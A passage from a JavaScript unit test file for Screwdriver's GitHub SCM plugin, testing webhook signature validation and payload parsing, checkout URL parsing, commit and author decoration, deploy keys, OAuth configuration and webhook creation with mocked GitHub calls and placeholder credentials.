                    type: 'repo',
                    username: 'Codertocat',
                    hookId: '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29',
                    scmContext: 'github:github.com',
                    ref: 'simple-tag'
                });
            });
        });

        it('resolves null for a create branch event payload', () => {
            testHeaders['x-github-event'] = 'create';
            testHeaders['x-hub-signature'] = 'sha1=37f2e1af8e0962fa9efc3192a6a22ba08f07c2b5';
            testPayloadTag.ref_type = 'branch';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadTag)).then(result => {
                assert.isNull(result);
            });
        });

        it('resolves null for a push repository tag event payload', () => {
            testHeaders['x-github-event'] = 'push';
            testHeaders['x-hub-signature'] = 'sha1=c3d5ae557c6f37a24d5887f1d642a6674d8f11fb';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadPushTag)).then(result => {
                assert.isNull(result);
            });
        });

        it('resolves null for a pull request payload with an unsupported action', () => {
            testHeaders['x-hub-signature'] = 'sha1=4fe5c8f4a7e4b76a4bd46b4693e87dadf9bec110';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadBadAction)).then(result => {
                assert.isNull(result);
            });
        });

        it('rejects for a pull request payload from incorrect ghe enterprise cloud', () => {
            const scmGHEC = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'defghijk',
                gheCloud: true,
                gheCloudSlug: 'ghe-slug',
                gheCloudCookie: 'github-example-github.com',
                gheCloudContext: 'github:example.github.com',
                secret: 'somesecret'
            });

            const testPayloadPrBadSlug = Object.assign(JSON.parse(JSON.stringify(testPrOpenedEnterpriseCloud)), {
                enterprise: {
                    id: 1234,
                    slug: 'bad-slug'
                }
            });

            const overrideTestHeaders = {
                ...testHeaders,
                'x-hub-signature': `sha1=${crypto.createHmac('sha1', 'somesecret').update(JSON.stringify(testPayloadPrBadSlug)).digest('hex')}`
            };

            return scmGHEC
                .parseHook(overrideTestHeaders, JSON.stringify(testPayloadPrBadSlug))
                .then(() => {
                    assert.fail('This should not fail the tests');
                })
                .catch(err => {
                    assert.include(err.message, 'Skipping incorrect scm context for hook parsing');
                    assert.strictEqual(err.statusCode, 400);
                });
        });

        it('parses a payload for a pull request event payload', () => {
            testHeaders['x-hub-signature'] = 'sha1=41d0508ffed278fde2fd5a84fd75c109a7039f90';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadOpen)).then(result => {
                commonPullRequestParse.action = 'opened';
                assert.deepEqual(result, commonPullRequestParse);
            });
        });

        it('parses a payload for a forked pull request event payload', () => {
            testHeaders['x-hub-signature'] = 'sha1=3b5d95f319ab1cdc8b5753495df12ce74b8075d6';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadOpenFork)).then(result => {
                commonPullRequestParse.prSource = 'fork';
                commonPullRequestParse.action = 'opened';
                assert.deepEqual(result, commonPullRequestParse);
            });
        });

        it('parses a payload for a pull request being closed', () => {
            testHeaders['x-hub-signature'] = 'sha1=2d51c3a4eaab65832c119ec3db951de54ec38736';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadClose)).then(result => {
                commonPullRequestParse.action = 'closed';
                assert.deepEqual(result, commonPullRequestParse);
            });
        });

        it('parses a payload for a pull request being synchronized', () => {
            testHeaders['x-hub-signature'] = 'sha1=583afb7551c9bc412f7496bc840b027931e97846';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadSync)).then(result => {
                commonPullRequestParse.action = 'synchronized';
                assert.deepEqual(result, commonPullRequestParse);
            });
        });

        it('resolves null when parsing an unsupported event payload', () => {
            testHeaders['x-github-event'] = 'ping';
            testHeaders['x-hub-signature'] = 'sha1=1b51a3f9f548fdacab52c0e83f9a63f8cbb4b591';

            return scm.parseHook(testHeaders, JSON.stringify(testPayloadPing)).then(result => {
                assert.isNull(result);
            });
        });

        it('rejects when ssh host is not valid', () => {
            const overrideTestHeaders = {
                ...testHeaders,
                'x-hub-signature': `sha1=${crypto.createHmac('sha1', 'somesecret').update(JSON.stringify(testPayloadPingBadSshHost)).digest('hex')}`
            };

            return scm
                .parseHook(overrideTestHeaders, JSON.stringify(testPayloadPingBadSshHost))
                .then(() => {
                    assert.fail('This should not fail the tests');
                })
                .catch(err => {
                    assert.include(err.message, 'Incorrect checkout SshHost');
                    assert.strictEqual(err.statusCode, 400);
                });
        });

        it('rejects when signature is not valid', () => {
            testHeaders['x-hub-signature'] = 'sha1=25cebb8fff2c10ec8d0712e3ab0163218d375492';

            return scm
                .parseHook(testHeaders, JSON.stringify(testPayloadPing))
                .then(() => {
                    assert.fail('This should not fail the tests');
                })
                .catch(err => {
                    assert.equal(err.message, 'Invalid webhook signature');
                    assert.strictEqual(err.statusCode, 400);
                });
        });

        it('accepts x-hub-signature-256 as the webhook signature', () => {
            const payloadText = JSON.stringify(testPayloadPush);
            const headers = {
                'x-hub-signature-256': `sha256=${crypto
                    .createHmac('sha256', 'somesecret')
                    .update(payloadText)
                    .digest('hex')}`,
                'x-github-event': 'push',
                'x-github-delivery': '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29'
            };

            return scm.parseHook(headers, payloadText).then(result => {
                assert.deepEqual(result, {
                    action: 'push',
                    branch: 'master',
                    checkoutUrl: 'git@github.com:baxterthehacker/public-repo.git',
                    sha: '0d1a26e67d8f5eaf1f6ba5c57fc3c7d91ac0fd1c',
                    type: 'repo',
                    username: 'baxterthehacker2',
                    commitAuthors: ['baxterthehacker'],
                    lastCommitMessage: 'lastcommitmessage',
                    hookId: '3c77bf80-9a2f-11e6-80d6-72f7fe03ea29',
                    scmContext: 'github:github.com',
                    ref: 'refs/heads/master',
                    addedFiles: ['README.md'],
                    modifiedFiles: ['README.md', 'package.json'],
                    removedFiles: ['screwdriver.yaml']
                });
            });
        });

        it('rejects webhooks with no signature header', () => {
            delete testHeaders['x-hub-signature'];

            return scm
                .parseHook(testHeaders, JSON.stringify(testPayloadPush))
                .then(() => {
                    assert.fail('This should not fail the tests');
                })
                .catch(err => {
                    assert.match(err.message, /Missing webhook signature/);
                    assert.strictEqual(err.statusCode, 400);
                });
        });

        [
            { event: 'pull_request', payload: testPayloadOpen, missingPath: 'pull_request.head.sha' },
            { event: 'pull_request', payload: testPayloadOpen, missingPath: 'pull_request.base.repo.id' },
            { event: 'pull_request', payload: testPayloadOpen, missingPath: 'pull_request.head.repo.id' },
            { event: 'push', payload: testPayloadPush, missingPath: 'repository.ssh_url' },
            { event: 'push', payload: testPayloadPush, missingPath: 'after' },
            { event: 'release', payload: testPayloadRelease, missingPath: 'release.tag_name' },
            { event: 'release', payload: testPayloadRelease, missingPath: 'repository.default_branch' },
            { event: 'create', payload: testPayloadTag, missingPath: 'ref_type' },
            { event: 'create', payload: testPayloadTag, missingPath: 'repository.default_branch' }
        ].forEach(({ event, payload, missingPath }) => {
            it(`rejects a ${event} payload missing ${missingPath}`, () => {
                const clonedPayload = JSON.parse(JSON.stringify(payload));
                const keys = missingPath.split('.');
                const lastKey = keys.pop();
                const parent = keys.reduce((obj, key) => obj[key], clonedPayload);

                delete parent[lastKey];

                const payloadText = JSON.stringify(clonedPayload);
                const headers = {
                    ...testHeaders,
                    'x-github-event': event,
                    'x-hub-signature': `sha1=${crypto.createHmac('sha1', 'somesecret').update(payloadText).digest('hex')}`
                };

                return scm
                    .parseHook(headers, payloadText)
                    .then(() => {
                        assert.fail('This should not fail the tests');
                    })
                    .catch(err => {
                        assert.match(err.message, /Invalid webhook payload/);
                        assert.strictEqual(err.statusCode, 400);
                    });
            });
        });

        it('rejects a push payload with a commit missing author', () => {
            const payload = JSON.parse(JSON.stringify(testPayloadPush));

            payload.commits = [{}];

            const payloadText = JSON.stringify(payload);
            const headers = {
                ...testHeaders,
                'x-github-event': 'push',
                'x-hub-signature': `sha1=${crypto.createHmac('sha1', 'somesecret').update(payloadText).digest('hex')}`
            };

            return scm
                .parseHook(headers, payloadText)
                .then(() => {
                    assert.fail('This should not fail the tests');
                })
                .catch(err => {
                    assert.match(err.message, /Invalid webhook payload/);
                    assert.strictEqual(err.statusCode, 400);
                });
        });
    });

    describe('parseUrl', () => {
        let checkoutUrl;
        const repoData = {
            id: 8675309,
            full_name: 'iAm/theCaptain',
            default_branch: 'main'
        };
        const token = 'mygithubapitoken';
        let repoInfo;

        beforeEach(() => {
            checkoutUrl = 'git@github.com:iAm/theCaptain.git#boat';
            repoInfo = {
                host: 'github.com',
                repo: 'theCaptain',
                owner: 'iAm'
            };
        });

        it('parses a complete ssh url', () => {
            githubMock.repos.get.resolves({ data: repoData });

            return scm
                .parseUrl({
                    checkoutUrl,
                    token
                })
                .then(result => {
                    assert.strictEqual(result, 'github.com:8675309:boat');

                    assert.calledWith(githubMock.repos.get, sinon.match(repoInfo));
                    assert.calledWith(
                        githubMock.repos.get,
                        sinon.match({
                            branch: 'boat'
                        })
                    );
                });
        });

        it('parses a ssh url with rootDir passed in', () => {
            githubMock.repos.get.resolves({ data: repoData });

            return scm
                .parseUrl({
                    checkoutUrl,
                    token,
                    rootDir: 'src/app/component'
                })
                .then(result => {
                    assert.strictEqual(result, 'github.com:8675309:boat:src/app/component');
                    assert.calledWith(githubMock.repos.get, sinon.match(repoInfo));
                    assert.calledWith(
                        githubMock.repos.get,
                        sinon.match({
                            branch: 'boat'
                        })
                    );
                });
        });

        it('parses a complete ssh url with rootDir', () => {
            githubMock.repos.get.resolves({ data: repoData });

            return scm
                .parseUrl({
                    checkoutUrl: 'git@github.com:iAm/theCaptain.git#boat:path/to/water',
                    token,
                    rootDir: ''
                })
                .then(result => {
                    assert.strictEqual(result, 'github.com:8675309:boat:path/to/water');
                    assert.calledWith(githubMock.repos.get, sinon.match(repoInfo));
                    assert.calledWith(
                        githubMock.repos.get,
                        sinon.match({
                            rootDir: 'path/to/water'
                        })
                    );
                });
        });

        it('parses a ssh url, defaulting the branch to default branch', () => {
            checkoutUrl = 'git@github.com:iAm/theCaptain.git';
            repoInfo.branch = undefined;
            githubMock.repos.get.resolves({ data: repoData });

            return scm
                .parseUrl({
                    checkoutUrl,
                    token
                })
                .then(result => {
                    assert.strictEqual(result, 'github.com:8675309:main');
                    assert.calledWith(githubMock.repos.get, sinon.match(repoInfo));
                });
        });

        it('reuses request-local cache entries', async () => {
            const requestCache = new Map();

            githubMock.repos.get.resolves({ data: repoData });

            const first = await scm.withRequestCache(requestCache, () =>
                scm.parseUrl({
                    checkoutUrl,
                    token
                })
            );
            const second = await scm.withRequestCache(requestCache, () =>
                scm.parseUrl({
                    checkoutUrl,
                    token
                })
            );

            assert.strictEqual(first, 'github.com:8675309:boat');
            assert.strictEqual(second, 'github.com:8675309:boat');
            assert.calledOnce(githubMock.repos.get);
        });

        it('rejects when unable to match', () => {
            const invalidCheckoutUrl = 'invalidCheckoutUrl';

            // eslint-disable-next-line no-underscore-dangle
            return scm
                ._parseUrl({
                    checkoutUrl: invalidCheckoutUrl,
                    token
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    err => {
                        assert.match(err.message, /Invalid scmUrl/);
                    }
                );
        });

        it('rejects when repo does not exist', () => {
            const notFoundError = new Error('not found');

            notFoundError.status = 404;

            githubMock.repos.get.rejects(notFoundError);

            return scm
                .parseUrl({
                    checkoutUrl,
                    token
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    err => {
                        assert.match(err.message, 'Cannot find repository');
                        assert.strictEqual(err.statusCode, 404);
                    }
                );
        });

        it('rejects when failing to communicate with github', () => {
            const expectedError = new Error('errorCommunicatingWithGithub');

            expectedError.status = 500;
            githubMock.repos.get.rejects(expectedError);

            return scm
                .parseUrl({
                    checkoutUrl,
                    token
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    err => {
                        assert.deepEqual(err.message, expectedError.message);
                        assert.strictEqual(err.statusCode, 500);
                        assert.calledWith(githubMock.repos.get, sinon.match(repoInfo));
                        assert.calledWith(
                            githubMock.repos.get,
                            sinon.match({
                                branch: 'boat'
                            })
                        );
                    }
                );
        });

        it('rejects when passed checkoutUrl of another host', () => {
            const message = 'This checkoutUrl is not supported for your current login host.';

            checkoutUrl = 'git@github.screwdriver.cd:iAm/theCaptain.git#boat';

            return scm
                .parseUrl({
                    checkoutUrl,
                    token
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    err => {
                        assert.match(err.message, message);
                        assert.strictEqual(err.statusCode, 400);
                    }
                );
        });
    });

    describe('decorateAuthor', () => {
        const username = 'notmrkent';

        it('decorates a github user', () => {
            githubMock.users.getByUsername.resolves({
                data: {
                    login: username,
                    id: 2042,
                    avatar_url: 'https://avatars.githubusercontent.com/u/2042?v=3',
                    html_url: `https://github.com/${username}`,
                    name: 'Klark Cent'
                }
            });

            return scm
                .decorateAuthor({
                    token: 'tokenfordecorateauthor',
                    username
                })
                .then(data => {
                    assert.deepEqual(data, {
                        id: '2042',
                        avatar: 'https://avatars.githubusercontent.com/u/2042?v=3',
                        name: 'Klark Cent',
                        url: `https://github.com/${username}`,
                        username
                    });

                    assert.calledWith(githubMock.users.getByUsername, {
                        username
                    });
                });
        });

        it('defaults to username when display name does not exist', () => {
            githubMock.users.getByUsername.resolves({
                data: {
                    login: username,
                    id: 2042,
                    avatar_url: 'https://avatars.githubusercontent.com/u/2042?v=3',
                    html_url: `https://github.com/${username}`,
                    name: null
                }
            });

            return scm
                .decorateAuthor({
                    token: 'tokenfordecorateauthor',
                    username
                })
                .then(data => {
                    assert.deepEqual(data, {
                        id: '2042',
                        avatar: 'https://avatars.githubusercontent.com/u/2042?v=3',
                        name: username,
                        url: `https://github.com/${username}`,
                        username
                    });

                    assert.calledWith(githubMock.users.getByUsername, {
                        username
                    });
                });
        });

        it('rejects when failing to communicate with github', () => {
            const testError = new Error('someGithubCommError');

            githubMock.users.getByUsername.rejects(testError);

            return scm
                .decorateAuthor({
                    token: 'randomtoken',
                    username
                })
                .then(author => {
                    assert.calledWith(githubMock.users.getByUsername, {
                        username
                    });
                    assert.deepEqual(
                        {
                            id: '',
                            avatar: 'https://cd.screwdriver.cd/assets/unknown_user.png',
                            name: username,
                            username,
                            url: 'https://cd.screwdriver.cd/'
                        },
                        author
                    );
                });
        });
    });

    describe('decorateCommit', () => {
        const repoName = 'peel';
        const repoOwner = 'banana';
        const scmId = '089253';
        const scmUri = `internal-ghe.mycompany.com:${scmId}:yummy`;
        const sha = '26516f13718705497086a00929eedf45eb729fe6';
        const username = 'notbrucewayne';

        beforeEach(() => {
            githubMock.users.getByUsername.resolves({
                data: {
                    login: username,
                    id: 1234567,
                    avatar_url: 'https://avatars.githubusercontent.com/u/1234567?v=3',
                    html_url: `https://internal-ghe.mycompany.com/${username}`,
                    name: 'Batman Wayne'
                }
            });

            githubMock.request.resolves({
                data: {
                    full_name: `${repoOwner}/${repoName}`
                }
            });
        });

        it('decorates a commit', () => {
            githubMock.repos.getCommit.resolves({
                data: {
                    commit: {
                        message: 'some commit message that is here'
                    },
                    author: {
                        login: username
                    },
                    html_url: 'https://link.to/commitDiff'
                }
            });

            scm = new GithubScm({
                fusebox: {
                    retry: {
                        minTimeout: 1
                    }
                },
                readOnly: {},
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                commentUserToken: 'sometoken',
                gheHost: 'internal-ghe.mycompany.com'
            });

            return scm
                .decorateCommit({
                    scmUri,
                    sha,
                    token: 'tokenfordecoratecommit'
                })
                .then(data => {
                    assert.deepEqual(data, {
                        author: {
                            id: '1234567',
                            avatar: 'https://avatars.githubusercontent.com/u/1234567?v=3',
                            name: 'Batman Wayne',
                            url: 'https://internal-ghe.mycompany.com/notbrucewayne',
                            username: 'notbrucewayne'
                        },
                        committer: {
                            avatar: 'https://cd.screwdriver.cd/assets/unknown_user.png',
                            name: 'n/a',
                            username: 'n/a',
                            url: 'https://cd.screwdriver.cd/'
                        },
                        message: 'some commit message that is here',
                        url: 'https://link.to/commitDiff'
                    });

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: scmId });
                    assert.calledWith(githubMock.repos.getCommit, {
                        owner: repoOwner,
                        repo: repoName,
                        ref: sha
                    });
                    assert.calledWith(githubMock.users.getByUsername, {
                        username
                    });
                });
        });

        it('decorates a commit when scmRepo is passed', () => {
            githubMock.repos.getCommit.resolves({
                data: {
                    commit: {
                        message: 'some commit message that is here'
                    },
                    author: {
                        login: username
                    },
                    html_url: 'https://link.to/commitDiff'
                }
            });

            scm = new GithubScm({
                fusebox: {
                    retry: {
                        minTimeout: 1
                    }
                },
                readOnly: {},
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                commentUserToken: 'sometoken',
                gheHost: 'internal-ghe.mycompany.com'
            });

            return scm
                .decorateCommit({
                    scmUri,
                    sha,
                    token: 'tokenfordecoratecommit',
                    scmRepo: {
                        branch: 'branch',
                        url: `https://github.com/${repoOwner}/${repoName}/tree/branch`,
                        name: `${repoOwner}/${repoName}`
                    }
                })
                .then(data => {
                    assert.deepEqual(data, {
                        author: {
                            id: '1234567',
                            avatar: 'https://avatars.githubusercontent.com/u/1234567?v=3',
                            name: 'Batman Wayne',
                            url: 'https://internal-ghe.mycompany.com/notbrucewayne',
                            username: 'notbrucewayne'
                        },
                        committer: {
                            avatar: 'https://cd.screwdriver.cd/assets/unknown_user.png',
                            name: 'n/a',
                            username: 'n/a',
                            url: 'https://cd.screwdriver.cd/'
                        },
                        message: 'some commit message that is here',
                        url: 'https://link.to/commitDiff'
                    });

                    assert.notCalled(githubMock.request);
                    assert.calledWith(githubMock.repos.getCommit, {
                        owner: repoOwner,
                        repo: repoName,
                        ref: sha
                    });
                    assert.calledWith(githubMock.users.getByUsername, {
                        username
                    });
                });
        });

        it('defaults author data to empty if author is missing', () => {
            githubMock.repos.getCommit.resolves({
                data: {
                    commit: {
                        message: 'some commit message that is here'
                    },
                    author: null,
                    html_url: 'https://link.to/commitDiff'
                }
            });
            githubMock.users.getByUsername.resolves();

            scm = new GithubScm({
                fusebox: {
                    retry: {
                        minTimeout: 1
                    }
                },
                readOnly: {},
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                commentUserToken: 'sometoken',
                gheHost: 'internal-ghe.mycompany.com'
            });

            return scm
                .decorateCommit({
                    scmUri,
                    sha,
                    token: 'tokenfordecoratecommit'
                })
                .then(data => {
                    assert.deepEqual(data, {
                        author: {
                            avatar: 'https://cd.screwdriver.cd/assets/unknown_user.png',
                            name: 'n/a',
                            url: 'https://cd.screwdriver.cd/',
                            username: 'n/a'
                        },
                        committer: {
                            avatar: 'https://cd.screwdriver.cd/assets/unknown_user.png',
                            name: 'n/a',
                            url: 'https://cd.screwdriver.cd/',
                            username: 'n/a'
                        },
                        message: 'some commit message that is here',
                        url: 'https://link.to/commitDiff'
                    });

                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: scmId });
                    assert.calledWith(githubMock.repos.getCommit, {
                        owner: repoOwner,
                        repo: repoName,
                        ref: sha
                    });
                    assert.callCount(githubMock.users.getByUsername, 0);
                });
        });

        it('rejects when failing to communicate with github', () => {
            const testError = new Error('theErrIexpect');

            githubMock.repos.getCommit.rejects(testError);

            scm = new GithubScm({
                fusebox: {
                    retry: {
                        minTimeout: 1
                    }
                },
                readOnly: {},
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                commentUserToken: 'sometoken',
                gheHost: 'internal-ghe.mycompany.com'
            });

            return scm
                .decorateCommit({
                    scmUri,
                    sha,
                    token: 'tokenforfailingtodecorate'
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    err => {
                        assert.deepEqual(err, testError);

                        assert.calledWith(githubMock.repos.getCommit, {
                            owner: 'banana',
                            repo: 'peel',
                            ref: sha
                        });
                    }
                );
        });
    });

    describe('decorateUrl', () => {
        it('decorates a scm uri', () => {
            const scmUri = 'github.com:102498:boat!"#$%&\'()-=|@`{;+]},<.>/　🚗';

            githubMock.request.resolves({
                data: {
                    full_name: 'iAm/theCaptain',
                    private: false
                }
            });

            return scm
                .decorateUrl({
                    scmUri,
                    token: 'mytokenfortesting'
                })
                .then(data => {
                    assert.deepEqual(data, {
                        branch: 'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗',
                        name: 'iAm/theCaptain',
                        url: `https://github.com/iAm/theCaptain/tree/${encodeURIComponent(
                            'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗'
                        )}`,
                        rootDir: '',
                        private: false
                    });
                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '102498' });
                });
        });

        it('decorates a scm uri associated with a private repo', () => {
            const scmUri = 'github.com:102498:boat!"#$%&\'()-=|@`{;+]},<.>/　🚗';

            githubMock.request.resolves({
                data: {
                    full_name: 'iAm/theCaptain',
                    private: true,
                    visibility: 'private'
                }
            });

            return scm
                .decorateUrl({
                    scmUri,
                    token: 'mytokenfortesting'
                })
                .then(data => {
                    assert.deepEqual(data, {
                        branch: 'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗',
                        name: 'iAm/theCaptain',
                        url: `https://github.com/iAm/theCaptain/tree/${encodeURIComponent(
                            'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗'
                        )}`,
                        rootDir: '',
                        private: true
                    });
                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '102498' });
                });
        });

        it('decorates a scm uri associated with an internal repo', () => {
            const scmUri = 'github.com:102498:boat!"#$%&\'()-=|@`{;+]},<.>/　🚗';

            githubMock.request.resolves({
                data: {
                    full_name: 'iAm/theCaptain',
                    private: true,
                    visibility: 'internal'
                }
            });

            return scm
                .decorateUrl({
                    scmUri,
                    token: 'mytokenfortesting'
                })
                .then(data => {
                    assert.deepEqual(data, {
                        branch: 'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗',
                        name: 'iAm/theCaptain',
                        url: `https://github.com/iAm/theCaptain/tree/${encodeURIComponent(
                            'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗'
                        )}`,
                        rootDir: '',
                        private: false
                    });
                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '102498' });
                });
        });

        it('decorates a scm uri with rootDir', () => {
            const scmUri = 'github.com:102498:boat!"#$%&\'()-=|@`{;+]},<.>/　🚗:src/app/component';

            githubMock.request.resolves({
                data: {
                    full_name: 'iAm/theCaptain',
                    private: false
                }
            });

            return scm
                .decorateUrl({
                    scmUri,
                    token: 'mytokenfortesting'
                })
                .then(data => {
                    assert.deepEqual(data, {
                        branch: 'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗',
                        name: 'iAm/theCaptain',
                        url: `https://github.com/iAm/theCaptain/tree/${encodeURIComponent(
                            'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗/src/app/component'
                        )}`,
                        rootDir: 'src/app/component',
                        private: false
                    });
                    assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '102498' });
                });
        });

        it('decorates a scm uri without querying github when scmRepo is passed', () => {
            const scmUri = 'github.com:102498:boat!"#$%&\'()-=|@`{;+]},<.>/　🚗';
            const scmRepo = {
                branch: 'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗',
                url: `https://github.com/iAm/theCaptain/tree/${encodeURIComponent(
                    'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗'
                )}`,
                name: 'iAm/theCaptain'
            };

            return scm
                .decorateUrl({
                    scmUri,
                    scmRepo,
                    token: 'mytokenfortesting'
                })
                .then(data => {
                    assert.deepEqual(data, {
                        branch: 'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗',
                        name: 'iAm/theCaptain',
                        url: `https://github.com/iAm/theCaptain/tree/${encodeURIComponent(
                            'boat!"#$%&\'()-=|@`{;+]},<.>/　🚗'
                        )}`,
                        rootDir: '',
                        private: false
                    });

                    assert.notCalled(githubMock.request);
                });
        });

        it('rejects when github lookup fails', () => {
            const scmUri = 'github.com:102498:boat';
            const testError = new Error('decorateUrlError');

            githubMock.request.rejects(testError);

            return scm
                .decorateUrl({
                    scmUri,
                    token: 'mytokenfortesting'
                })
                .then(
                    () => {
                        assert.fail('This should not fail the test');
                    },
                    err => {
                        assert.deepEqual(err, testError);

                        assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '102498' });
                    }
                );
        });
    });

    describe('generateDeployKey', () => {
        it('returns a public and private key pair object', () =>
            scm.generateDeployKey().then(keys => {
                assert.isObject(keys);
                assert.property(keys, 'pubKey');
                assert.property(keys, 'key');
            }));
    });

    describe('addDeployKey', () => {
        const addDepKeyConfig = {
            checkoutUrl: 'git@github.com:baxterthehacker/public-repo.git',
            token: 'token'
        };
        const pubKey = 'public_key';
        const privKey = 'private_Key';
        let generateDeployKeyStub;

        beforeEach(() => {
            generateDeployKeyStub = sinon.stub(scm, 'generateDeployKey');
        });

        afterEach(() => {
            generateDeployKeyStub.restore();
        });

        it('returns a private key', async () => {
            githubMock.repos.createDeployKey.resolves({ data: pubKey });
            generateDeployKeyStub.returns(Promise.resolve({ pubKey, key: privKey }));

            return scm.addDeployKey(addDepKeyConfig).then(privateKey => {
                assert.isString(privateKey);
                assert.deepEqual(privateKey, privKey);
            });
        });
    });

    describe('getBellConfiguration', () => {
        it('returns a default configuration', () =>
            scm.getBellConfiguration().then(config => {
                assert.deepEqual(config, {
                    'github:github.com': {
                        clientId: 'abcdefg',
                        clientSecret: 'hijklmno',
                        config: {
                            uri: 'https://github.com'
                        },
                        forceHttps: false,
                        isSecure: false,
                        provider: 'github',
                        cookie: 'github-github.com',
                        scope: ['admin:repo_hook', 'read:org', 'repo:status']
                    }
                });
            }));

        it('returns configuration for github enterprise', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                gheHost: 'github.screwdriver.cd',
                secret: 'somesecret'
            });

            return scm.getBellConfiguration().then(config => {
                assert.deepEqual(config, {
                    'github:github.screwdriver.cd': {
                        clientId: 'abcdefg',
                        clientSecret: 'hijklmno',
                        config: {
                            uri: 'https://github.screwdriver.cd'
                        },
                        forceHttps: false,
                        isSecure: false,
                        provider: 'github',
                        cookie: 'github-github.screwdriver.cd',
                        scope: ['admin:repo_hook', 'read:org', 'repo:status']
                    }
                });
            });
        });

        it('returns configuration for github enterprise cloud', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'defghijk',
                gheCloud: true,
                gheCloudSlug: 'ghe-slug',
                gheCloudCookie: 'github-example-github.com',
                gheCloudContext: 'github:example.github.com',
                secret: 'somesecret'
            });

            return scm.getBellConfiguration().then(config => {
                assert.deepEqual(config, {
                    'github:example.github.com': {
                        clientId: 'abcdefg',
                        clientSecret: 'defghijk',
                        forceHttps: false,
                        isSecure: false,
                        provider: 'github',
                        cookie: 'github-example-github.com',
                        scope: ['admin:repo_hook', 'read:org', 'repo:status', 'read:enterprise', 'read:user']
                    }
                });
            });
        });

        it('add repo scope to support private repo', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                gheHost: 'github.screwdriver.cd',
                secret: 'somesecret',
                privateRepo: true
            });

            return scm.getBellConfiguration().then(config => {
                assert.deepEqual(config, {
                    'github:github.screwdriver.cd': {
                        clientId: 'abcdefg',
                        clientSecret: 'hijklmno',
                        config: {
                            uri: 'https://github.screwdriver.cd'
                        },
                        forceHttps: false,
                        isSecure: false,
                        provider: 'github',
                        cookie: 'github-github.screwdriver.cd',
                        scope: ['admin:repo_hook', 'read:org', 'repo:status', 'repo']
                    }
                });
            });
        });

        it('adds enterprise scope to support GraphQL queries', () => {
            scm = new GithubScm({
                oauthClientId: 'abcdefg',
                oauthClientSecret: 'hijklmno',
                secret: 'somesecret',
                gheCloud: true,
                gheCloudSlug: 'ghe-slug'
            });

            return scm.getBellConfiguration().then(config => {
                assert.deepEqual(config, {
                    'github:github.com': {
                        clientId: 'abcdefg',
                        clientSecret: 'hijklmno',
                        forceHttps: false,
                        isSecure: false,
                        provider: 'github',
                        cookie: 'github-github.com',
                        scope: ['admin:repo_hook', 'read:org', 'repo:status', 'read:enterprise', 'read:user']
                    }
                });
            });
        });
    });

    describe('addWebhook', () => {
        const webhookConfig = {
            scmUri: 'github.com:1263:branchName',
            token: 'fakeToken',
            webhookUrl: 'https://somewhere.in/the/interwebs',
            actions: ['push', 'pull_request', 'create', 'release']
        };

        beforeEach(() => {
            githubMock.request.resolves({
                data: {
                    full_name: 'dolores/violentdelights'
                }
            });
            githubMock.repos.listWebhooks.resolves({
                data: [
                    {
                        config: { url: 'https://somewhere.in/the/interwebs' },
                        id: 783150
                    }
                ]
            });
        });

        it('add a hook', () => {
            githubMock.repos.listWebhooks.resolves({ data: [] });
            githubMock.repos.createWebhook.resolves({ data: [] });

            return scm.addWebhook(webhookConfig).then(() => {
                assert.calledWith(githubMock.request, 'GET /repositories/:id', { id: '1263' });
                assert.calledWith(githubMock.repos.createWebhook, {
                    active: true,
                    config: {
                        content_type: 'json',
                        secret: 'somesecret',
                        url: 'https://somewhere.in/the/interwebs'
                    },
                    events: webhookConfig.actions,
                    name: 'web',
                    owner: 'dolores',
                    repo: 'violentdelights'
                });
            });
        });

        it('add a hook when scmRepo is passed', () => {
            const configWithScmRepo = { ...webhookConfig };

            configWithScmRepo.scmRepo = {
                branch: 'branch',
                url: 'https://github.com/dolores/violentdelights/tree/branch',
                name: 'dolores/violentdelights'
            };

            githubMock.repos.listWebhooks.resolves({ data: [] });
            githubMock.repos.createWebhook.resolves({ data: [] });

            return scm.addWebhook(configWithScmRepo).then(() => {
                assert.notCalled(githubMock.request);
                assert.calledWith(githubMock.repos.createWebhook, {
                    active: true,
                    config: {
                        content_type: 'json',
                        secret: 'somesecret',
                        url: 'https://somewhere.in/the/interwebs'
                    },
